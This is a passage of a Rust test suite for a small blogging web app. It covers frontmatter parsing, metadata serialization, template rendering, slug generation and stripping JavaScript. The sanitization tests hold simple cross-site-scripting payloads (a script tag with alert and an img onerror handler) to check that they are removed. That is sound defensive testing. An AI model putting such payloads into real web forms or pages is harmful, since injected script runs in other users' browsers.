        let description2 = if random_content.chars().count() > 160 {
            let truncated: String = random_content.chars().take(160).collect();
            format!("{}...", truncated)
        } else {
            random_content.to_string()
        };

        assert_eq!(description2.chars().count(), 163);
        assert!(description2.ends_with("..."));

        let short_content = "🌟".repeat(50);
        assert_eq!(short_content.chars().count(), 50);

        let description3 = if short_content.chars().count() > 160 {
            let truncated: String = short_content.chars().take(160).collect();
            format!("{}...", truncated)
        } else {
            short_content.clone()
        };

        assert_eq!(description3.chars().count(), 50);
        assert!(!description3.ends_with("..."));
    }

    #[test]
    fn test_date_parsing_from_file() {
        // Test legacy format parsing
        let file_content = "January 15, 2024 | Test Author\n\n# Test Post\nThis is test content";
        let result = parse_legacy_frontmatter(file_content).unwrap();
        assert_eq!(result.title, "Test Post");
        assert_eq!(result.author, "Test Author");
        assert_eq!(
            result.created_at.format("%B %d, %Y").to_string(),
            "January 15, 2024"
        );
        assert_eq!(result.raw_content, "This is test content");

        let file_content_no_author = "March 22, 2023\n\n# Test Post\nContent";
        let result = parse_legacy_frontmatter(file_content_no_author).unwrap();
        assert_eq!(result.title, "Test Post");
        assert_eq!(result.author, "");
        assert_eq!(
            result.created_at.format("%B %d, %Y").to_string(),
            "March 22, 2023"
        );
        assert_eq!(result.raw_content, "Content");

        // Test YAML frontmatter parsing
        let yaml_content = "---\ntitle: My YAML Post\ndate: 2024-01-15\nauthor: John Doe\n---\n\nThis is YAML content";
        let result = parse_yaml_frontmatter(yaml_content).unwrap();
        assert_eq!(result.title, "My YAML Post");
        assert_eq!(result.author, "John Doe");
        assert_eq!(
            result.created_at.format("%Y-%m-%d").to_string(),
            "2024-01-15"
        );
        assert_eq!(result.raw_content, "This is YAML content");

        let yaml_no_author = "---\ntitle: No Author Post\ndate: 2023-03-22\n---\n\nContent here";
        let result = parse_yaml_frontmatter(yaml_no_author).unwrap();
        assert_eq!(result.title, "No Author Post");
        assert_eq!(result.author, "");
        assert_eq!(
            result.created_at.format("%Y-%m-%d").to_string(),
            "2023-03-22"
        );
        assert_eq!(result.raw_content, "Content here");

        let yaml_file =
            "---\ntitle: Auto Detected\ndate: 2024-06-01\nauthor: Auto\n---\n\nAuto content";
        assert!(yaml_file.starts_with("---\n"));
        let result = parse_yaml_frontmatter(yaml_file).unwrap();
        assert_eq!(result.title, "Auto Detected");

        let legacy_file = "June 01, 2024 | Legacy Author\n\n# Legacy Title\nLegacy content";
        assert!(!legacy_file.starts_with("---\n"));
        let result = parse_legacy_frontmatter(legacy_file).unwrap();
        assert_eq!(result.title, "Legacy Title");
    }

    #[test]
    fn test_frontmatter_generator_parsing() {
        // The generator line is captured from YAML frontmatter.
        let with_generator = "---\ntitle: Gen Post\ndate: 2024-01-15\nauthor: Author\ngenerator: nonograph v0.4.7\n---\n\nBody";
        let result = parse_yaml_frontmatter(with_generator).unwrap();
        assert_eq!(result.generator.as_deref(), Some("nonograph v0.4.7"));

        // Absent generator line -> None.
        let no_generator = "---\ntitle: No Gen\ndate: 2024-01-15\n---\n\nBody";
        let result = parse_yaml_frontmatter(no_generator).unwrap();
        assert_eq!(result.generator, None);

        // Present but empty generator line -> None (not Some("")).
        let empty_generator = "---\ntitle: Empty Gen\ndate: 2024-01-15\ngenerator:   \n---\n\nBody";
        let result = parse_yaml_frontmatter(empty_generator).unwrap();
        assert_eq!(result.generator, None);

        // Legacy frontmatter never carries a generator.
        let legacy = "January 15, 2024 | Author\n\n# Legacy\nBody";
        let result = parse_legacy_frontmatter(legacy).unwrap();
        assert_eq!(result.generator, None);
    }

    #[test]
    fn test_frontmatter_origin_parsing() {
        let with_origin = "---\ntitle: Archived Post\ndate: 2024-01-15\nauthor: Author\norigin: https://telegra.ph/Archived-Post-01-15\n---\n\nBody";
        let result = parse_yaml_frontmatter(with_origin).unwrap();
        assert_eq!(
            result.origin.as_deref(),
            Some("https://telegra.ph/Archived-Post-01-15")
        );

        let no_origin = "---\ntitle: No Origin\ndate: 2024-01-15\n---\n\nBody";
        let result = parse_yaml_frontmatter(no_origin).unwrap();
        assert_eq!(result.origin, None);

        let empty_origin = "---\ntitle: Empty Origin\ndate: 2024-01-15\norigin:   \n---\n\nBody";
        let result = parse_yaml_frontmatter(empty_origin).unwrap();
        assert_eq!(result.origin, None);

        let legacy = "January 15, 2024 | Author\n\n# Legacy\nBody";
        let result = parse_legacy_frontmatter(legacy).unwrap();
        assert_eq!(result.origin, None);
    }

    #[test]
    fn test_page_metadata_json_serialization() {
        // verifies the serialized shape and field names that clients depend on.
        let fm = parse_yaml_frontmatter(
            "---\ntitle: JSON Page\ndate: 2026-10-07\nauthor: Tester\ngenerator: nonograph v0.4.7\norigin: https://telegra.ph/JSON-Page-10-07\n---\n\nHello **world**.",
        )
        .unwrap();

        let metadata = PageMetadata {
            id: "json-page-10-07-2026".to_string(),
            title: fm.title,
            alias: fm.author,
            date: fm.created_at.format("%Y-%m-%d").to_string(),
            generator: fm.generator,
            origin: fm.origin,
            content: fm.raw_content,
        };

        let json: serde_json::Value =
            serde_json::from_str(&serde_json::to_string(&metadata).unwrap()).unwrap();

        assert_eq!(json["id"], "json-page-10-07-2026");
        assert_eq!(json["title"], "JSON Page");
        // The frontmatter `author` is exposed under the client-facing `alias`.
        assert_eq!(json["alias"], "Tester");
        assert_eq!(json["date"], "2026-10-07");
        assert_eq!(json["generator"], "nonograph v0.4.7");
        assert_eq!(json["origin"], "https://telegra.ph/JSON-Page-10-07");
        assert_eq!(json["content"], "Hello **world**.");

        // No `author` key leaks through, and no unexpected fields are present.
        assert!(json.get("author").is_none());
        assert_eq!(json.as_object().unwrap().len(), 7);
    }

    #[test]
    fn test_page_metadata_json_null_generator() {
        // A legacy page has no generator; it must serialize as JSON null, not
        // be omitted or fabricated.
        let fm = parse_legacy_frontmatter("January 15, 2024 | \n\n# Legacy\nBody text").unwrap();

        let metadata = PageMetadata {
            id: "legacy".to_string(),
            title: fm.title,
            alias: fm.author,
            date: fm.created_at.format("%Y-%m-%d").to_string(),
            generator: fm.generator,
            origin: fm.origin,
            content: fm.raw_content,
        };

        let json: serde_json::Value =
            serde_json::from_str(&serde_json::to_string(&metadata).unwrap()).unwrap();

        assert!(json["generator"].is_null());
        // Legacy pages were never archived from a source URL.
        assert!(json["origin"].is_null());
        // Anonymous legacy author -> empty alias string (not missing).
        assert_eq!(json["alias"], "");
        assert_eq!(json["title"], "Legacy");
    }

    #[test]
    fn test_yaml_frontmatter_sanitization() {
        // XSS in title
        let yaml = "---\ntitle: <script>alert('xss')</script>Clean Title\ndate: 2024-01-15\nauthor: <img src=x onerror=alert(1)>Safe Author\n---\n\nContent";
        let result = parse_yaml_frontmatter(yaml).unwrap();
        assert_eq!(result.title, "Clean Title");
        assert!(!result.title.contains("<script>"));
        assert_eq!(result.author, "Safe Author");
        assert!(!result.author.contains("<img"));
    }

    #[test]
    fn test_yaml_frontmatter_edge_cases() {
        let no_close = "---\ntitle: Test\ndate: 2024-01-15\nContent without closing";
        assert!(parse_yaml_frontmatter(no_close).is_none());

        let empty_fm = "---\n\n---\n\nContent";
        let result = parse_yaml_frontmatter(empty_fm).unwrap();
        assert_eq!(result.title, "Untitled");
        assert_eq!(result.author, "");
        assert_eq!(result.raw_content, "Content");

        let extra_fields = "---\ntitle: Test\ndate: 2024-01-15\nauthor: Author\nbackground: red\nflagged: true\n---\n\nContent";
        let result = parse_yaml_frontmatter(extra_fields).unwrap();
        assert_eq!(result.title, "Test");
        assert_eq!(result.author, "Author");
        assert_eq!(result.raw_content, "Content");

        let content_with_dashes = "---\ntitle: Dashes Test\ndate: 2024-01-15\n---\n\nSome content\n---\nMore content after dashes";
        let result = parse_yaml_frontmatter(content_with_dashes).unwrap();
        assert_eq!(result.title, "Dashes Test");
        assert_eq!(
            result.raw_content,
            "Some content\n---\nMore content after dashes"
        );

        let spaced = "---\ntitle:   Spaced Title  \ndate:  2024-01-15  \nauthor:   Spaced Author  \n---\n\nContent";
        let result = parse_yaml_frontmatter(spaced).unwrap();
        assert_eq!(result.title, "Spaced Title");
        assert_eq!(result.author, "Spaced Author");

        let no_blank = "---\ntitle: No Blank\ndate: 2024-01-15\n---\nContent directly";
        let result = parse_yaml_frontmatter(no_blank).unwrap();
        assert_eq!(result.title, "No Blank");
        assert_eq!(result.raw_content, "Content directly");
    }

    #[test]
    fn test_yaml_round_trip_unicode_symbols() {
        let temp_dir = tempfile::tempdir().unwrap();
        let temp_path = temp_dir.path().to_str().unwrap();
        std::fs::create_dir_all(temp_dir.path().join("content")).unwrap();

        let cases: Vec<(&str, &str, &str)> = vec![
            ("section", "\u{00a7}1.2 Legal Notice", "\u{00a9} Corp"),
            ("math", "\u{0394}x = \u{03c0}r\u{00b2}", "\u{2211}Author"),
            (
                "currency",
                "\u{00a3}100 + \u{20ac}200 + \u{00a5}300",
                "\u{20b9}User",
            ),
            (
                "arrows",
                "\u{2192} Forward \u{2190} Back",
                "\u{21d2} Author",
            ),
            (
                "misc",
                "\u{2713} Done \u{2717} Fail \u{2605} Star",
                "\u{266a} Music",
            ),
            (
                "fractions",
                "\u{00bc} + \u{00bd} = \u{00be}",
                "\u{00b1}Author",
            ),
            (
                "greek",
                "\u{03b1}\u{03b2}\u{03b3} Research",
                "Dr. \u{03b8}\u{03c6}",
            ),
            (
                "mixed",
                "\u{00a7}1: \u{0394}x > 0 & \u{03c0} \u{2248} 3.14",
                "O'\u{00d8}Brien \u{00a9}",
            ),
        ];

        for (id, title, author) in &cases {
            let post = Post {
                id: id.to_string(),
                title: parser::sanitize_text(title),
                author: parser::sanitize_text(author),
                content: String::new(),
                raw_content: "Content".to_string(),
                created_at: Utc::now(),
            };

            save::save_post_to_file_in_dir(&post, temp_path).unwrap();
            let file_content =
                std::fs::read_to_string(temp_dir.path().join(format!("content/{}.md", id)))
                    .unwrap();

            let title_line = file_content
                .lines()
                .find(|l| l.starts_with("title:"))
                .unwrap();
            assert!(
                !title_line.contains("&amp;") && !title_line.contains("&lt;"),
                "title has HTML entities for {}: {}",
                id,
                title_line
            );

            let fm = parse_yaml_frontmatter(&file_content).unwrap();
            assert_eq!(
                fm.title,
                parser::sanitize_text(title),
                "title round-trip failed for {}",
                id
            );
            assert_eq!(
                fm.author,
                parser::sanitize_text(author),
                "author round-trip failed for {}",
                id
            );
        }
    }

    #[test]
    fn test_opengraph_description_integration() {
        let storage = Arc::new(Mutex::new(PostCache::new(128)));

        let long_emoji_content = "🚀🎉🌟💯".repeat(50);
        let emoji_title = "Emoji Test Post";

        let post_id = generate_post_id(emoji_title, &storage).unwrap();
        let post = Post {
            id: post_id.clone(),
            title: emoji_title.to_string(),
            author: "test".to_string(),
            content: parser::render_markdown(&long_emoji_content),
            raw_content: long_emoji_content.clone(),
            created_at: Utc::now(),
        };

        let description = if post.raw_content.chars().count() > 160 {
            let truncated: String = post.raw_content.chars().take(160).collect();
            format!("{}...", truncated)
        } else {
            post.raw_content.clone()
        };

        assert_eq!(description.chars().count(), 163);
        assert!(description.starts_with("🚀🎉🌟💯"));
        assert!(description.ends_with("..."));

        let long_ascii_content =
            "This is a very long post content that should be truncated. ".repeat(10);
        let ascii_title = "Long ASCII Test";

        let post_id2 = generate_post_id(ascii_title, &storage).unwrap();
        let post2 = Post {
            id: post_id2.clone(),
            title: ascii_title.to_string(),
            author: "test".to_string(),
            content: parser::render_markdown(&long_ascii_content),
            raw_content: long_ascii_content.clone(),
            created_at: Utc::now(),
        };

        let description2 = if post2.raw_content.chars().count() > 160 {
            let truncated: String = post2.raw_content.chars().take(160).collect();
            format!("{}...", truncated)
        } else {
            post2.raw_content.clone()
        };

        assert_eq!(description2.chars().count(), 163);
        assert!(description2.starts_with("This is a very long"));
        assert!(description2.ends_with("..."));
    }

    #[test]
    fn test_template_context_building() {
        let mut context = HashMap::new();
        context.insert("title".to_string(), "Test Title".to_string());
        context.insert("content".to_string(), "Test Content".to_string());

        assert_eq!(context.get("title").unwrap(), "Test Title");
        assert_eq!(context.get("content").unwrap(), "Test Content");
        assert!(context.get("missing").is_none());
    }

    #[test]
    fn test_date_formatting() {
        let now = Utc::now();
        let formatted = now.format("%B %d, %Y").to_string();

        // Basic validation that the format works
        assert!(formatted.len() > 10); // Should be a reasonable length
        assert!(!formatted.contains("UTC")); // Should not contain time info
        assert!(!formatted.contains("at")); // Should not contain time info
    }

    #[test]
    fn test_date_format_output() {
        let now = Utc::now();
        let formatted = now.format("%B %d, %Y").to_string();

        // Should be format like "May 1, 2024" (shortest) or "January 15, 2024" (longer)
        assert!(formatted.len() >= 11); // At least "May 1, 2024" length
        assert!(formatted.contains(", "));
        assert!(!formatted.contains("UTC"));
        assert!(!formatted.contains(":"));

        // Example: "March 15, 2024" (no time, no timezone)
    }

    #[test]
    fn test_empty_input_validation() {
        assert!("".trim().is_empty());
        assert!("   ".trim().is_empty());
        assert!(!"hello".trim().is_empty());
        assert!(!"  hello  ".trim().is_empty());
    }

    #[test]
    fn test_ammonia_configuration() {
        // Test that ammonia is properly configured for our use case
        let safe_html = "<strong>Bold</strong> and <em>italic</em>";
        let cleaned = ammonia::clean(safe_html);
        assert!(cleaned.contains("<strong>"));
        assert!(cleaned.contains("<em>"));

        let unsafe_html = "<script>alert('xss')</script><strong>Safe</strong>";
        let cleaned_unsafe = ammonia::clean(unsafe_html);
        assert!(!cleaned_unsafe.contains("<script>"));
        assert!(cleaned_unsafe.contains("<strong>Safe</strong>"));
    }

    #[test]
    fn test_edge_cases() {
        // Test very short titles
        let short_title = "A";
        let storage = Arc::new(Mutex::new(PostCache::new(128)));
        let id = generate_post_id(short_title, &storage).unwrap();
        let date_str = Utc::now().format("%m-%d-%Y").to_string();
        let slug = id.strip_suffix(&format!("-{}", date_str)).unwrap_or(&id);
        assert!(
            slug.starts_with('a'),
            "expected slug to start with the title letter, got: {}",
            id
        );
        assert_eq!(
            slug.len(),
            3,
            "expected 1-char title padded to minimum slug length 3, got: {}",
            id
        );

        let special_only = "!@#$%^&*()";
        let result = generate_post_id(special_only, &storage);
        assert!(result.is_ok());

        // Test numeric titles
        let numeric = "12345";
        let id = generate_post_id(numeric, &storage);
        assert!(id.is_ok());
        assert!(id.unwrap().starts_with("12345-"));
    }

    #[test]
    fn test_alias_field_validation() {
        // Test valid alias field
        let valid_alias = "John Doe";
        assert!(valid_alias.len() <= 32);

        // Test alias at character limit
        let max_alias = "a".repeat(32);
        assert_eq!(max_alias.len(), 32);

        // Test alias over character limit
        let over_limit_alias = "a".repeat(33);
        assert!(over_limit_alias.len() > 32);

        // Test empty alias (should be allowed as it's optional)
        let empty_alias = "";
        assert!(empty_alias.is_empty());
    }

    #[test]
    fn test_alias_display_formatting() {
        // Test with alias
        let post_with_alias = Post {
            id: "test-alias-post".to_string(),
            title: "Test Post".to_string(),
            author: "Jane Smith".to_string(),
            content: "<p>Content</p>".to_string(),
            raw_content: "Content".to_string(),
            created_at: Utc::now(),
        };

        let alias_display = if post_with_alias.author.is_empty() {
            String::new()
        } else {
            format!("{} · ", post_with_alias.author)
        };
        assert_eq!(alias_display, "Jane Smith · ");

        // Test without alias
        let post_without_alias = Post {
            id: "test-no-alias-post".to_string(),
            title: "Test Post".to_string(),
            author: "".to_string(),
            content: "<p>Content</p>".to_string(),
            raw_content: "Content".to_string(),
            created_at: Utc::now(),
        };

        let alias_display_empty = if post_without_alias.author.is_empty() {
            String::new()
        } else {
            format!("{} · ", post_without_alias.author)
        };
        assert_eq!(alias_display_empty, "");
    }

    #[test]
    fn test_title_character_limit() {
        // Test valid title at limit
        let max_title = "a".repeat(128);
        assert_eq!(max_title.len(), 128);

        // Test title over limit
        let over_limit_title = "a".repeat(129);
        assert!(over_limit_title.len() > 128);

        // Test normal title
        let normal_title = "A Great Article Title";
        assert!(normal_title.len() <= 128);
    }

    #[test]
    fn test_static_page_template_rendering() {
        use std::fs;
        use tempfile::tempdir;

        // Create temporary directory for templates
        let temp_dir = tempdir().unwrap();
        let template_path = temp_dir.path().join("post.html");

        // Create a minimal template that includes all the variables used in static pages
        let template_content = r#"<html>
<head><title>{{title}}</title></head>
<body>
<h1>{{title}}</h1>
<div class="meta">{{author_display}}{{created_at}}</div>
<div class="content">{{content}}</div>
</body>
</html>"#;

        fs::write(&template_path, template_content).unwrap();

        // Test the template engine with the same context that static pages use
        let engine = TemplateEngine::new(temp_dir.path().to_str().unwrap());
        let mut context = HashMap::new();
        context.insert("title".to_string(), "Test Page".to_string());
        context.insert("content".to_string(), "<p>Test content</p>".to_string());
        context.insert("created_at".to_string(), "October 5, 2025".to_string());
        context.insert("author".to_string(), String::new());
        context.insert("author_display".to_string(), String::new());
        context.insert("created_at_iso".to_string(), String::new());
        context.insert("url".to_string(), "/test".to_string());
        context.insert("description".to_string(), String::new());

        let result = engine.render("post", &context).unwrap();

        // Verify no template variables remain unreplaced
        assert!(!result.contains("{{"));
        assert!(!result.contains("}}"));

        // Verify content is properly rendered
        assert!(result.contains("<title>Test Page</title>"));
        assert!(result.contains("<h1>Test Page</h1>"));
        assert!(result.contains("<p>Test content</p>"));
        assert!(result.contains("October 5, 2025"));
    }

    #[test]
    fn test_all_static_pages_template_variables() {
        use std::fs;
        use tempfile::tempdir;

        // Create temporary directory for templates
        let temp_dir = tempdir().unwrap();
        let template_path = temp_dir.path().join("post.html");

        // Create a template that uses all variables that could appear in static pages
        let template_content = r#"<html>
<head>
<title>{{title}}</title>
<meta property="og:title" content="{{title}}" />
<meta property="og:url" content="{{url}}" />
<meta property="og:description" content="{{description}}" />
<meta property="article:author" content="{{author}}" />
<meta property="article:published_time" content="{{created_at_iso}}" />
<meta name="author" content="{{author}}" />
</head>
<body>
<h1>{{title}}</h1>
<div class="article-meta">{{author_display}}{{created_at}}</div>
<div class="article-content">{{content}}</div>
</body>
</html>"#;

        fs::write(&template_path, template_content).unwrap();

        let engine = TemplateEngine::new(temp_dir.path().to_str().unwrap());

        // Test each static page type (api is served as a built-in plaintext
        // reference, not a template-rendered page, so it is excluded here).
        let pages = vec!["markup", "legal", "about"];

        for page_name in pages {
            let mut context = HashMap::new();
            context.insert("title".to_string(), format!("{} Page", page_name));
            context.insert("content".to_string(), "<p>Test content</p>".to_string());
            context.insert("created_at".to_string(), "October 5, 2025".to_string());
            context.insert("author".to_string(), String::new());
            context.insert("author_display".to_string(), String::new());
            context.insert("created_at_iso".to_string(), String::new());
            context.insert("url".to_string(), format!("/{}", page_name));
            context.insert("description".to_string(), String::new());

            let result = engine.render("post", &context).unwrap();

            // Verify no template variables remain unreplaced
            assert!(
                !result.contains("{{"),
                "Page {} has unreplaced template variables",
                page_name
            );
            assert!(
                !result.contains("}}"),
                "Page {} has unreplaced template variables",
                page_name
            );

            // Verify basic structure
            assert!(result.contains(&format!("<title>{} Page</title>", page_name)));
            assert!(result.contains(&format!("<h1>{} Page</h1>", page_name)));
            assert!(result.contains("October 5, 2025"));
        }
    }

    #[test]
    fn test_nojs_strip_javascript_from_template() {
        let html_with_js = r#"<html>
        <head><title>Test</title></head>
        <body>
            <p>Content before script</p>
            <script>
                const x = 1;
                alert('hello');
            </script>
            <p>Content after script</p>
        </body>
        </html>"#;

        let result = nojs::strip_javascript(html_with_js);

        assert!(!result.contains("<script"));
        assert!(!result.contains("const x = 1"));
        assert!(!result.contains("alert('hello')"));

        assert!(result.contains("Content before script"));
        assert!(result.contains("Content after script"));
        assert!(result.contains("<title>Test</title>"));
    }

    #[test]
    fn test_nojs_footer_link_replacement() {
        let post_id = "test-post-123";
        let html_with_footer = format!(
            r#"<div class="footer">
            <a href="/" target="_blank">write your own</a>
            <a href="/legal" target="_blank">legal</a>
            <a href="/api" target="_blank">api</a>
            <a href="/nojs/{}" target="_blank">nojs</a>
            <a href="https://github.com/du82/nonograph" target="_blank">source code</a>
        </div>"#,
            post_id
        );

        let result = html_with_footer
            .replace(
                &format!(r#"href="/nojs/{}"#, post_id),
                &format!(r#"href="/{}"#, post_id),
            )
            .replace(r#"target="_blank">nojs</a>"#, r#"target="_blank">js</a>"#);

        assert!(result.contains(&format!(r#"href="/{}"#, post_id)));
        assert!(!result.contains(&format!(r#"href="/nojs/{}"#, post_id)));

        assert!(result.contains(r#"target="_blank">js</a>"#));
        assert!(!result.contains(r#"target="_blank">nojs</a>"#));

        assert!(result.contains(r#"href="/" target="_blank">write your own</a>"#));
        assert!(result.contains(r#"href="/legal" target="_blank">legal</a>"#));
        assert!(result.contains(r#"href="/api" target="_blank">api</a>"#));
        assert!(result.contains(
            r#"href="https://github.com/du82/nonograph" target="_blank">source code</a>"#
        ));
    }
}
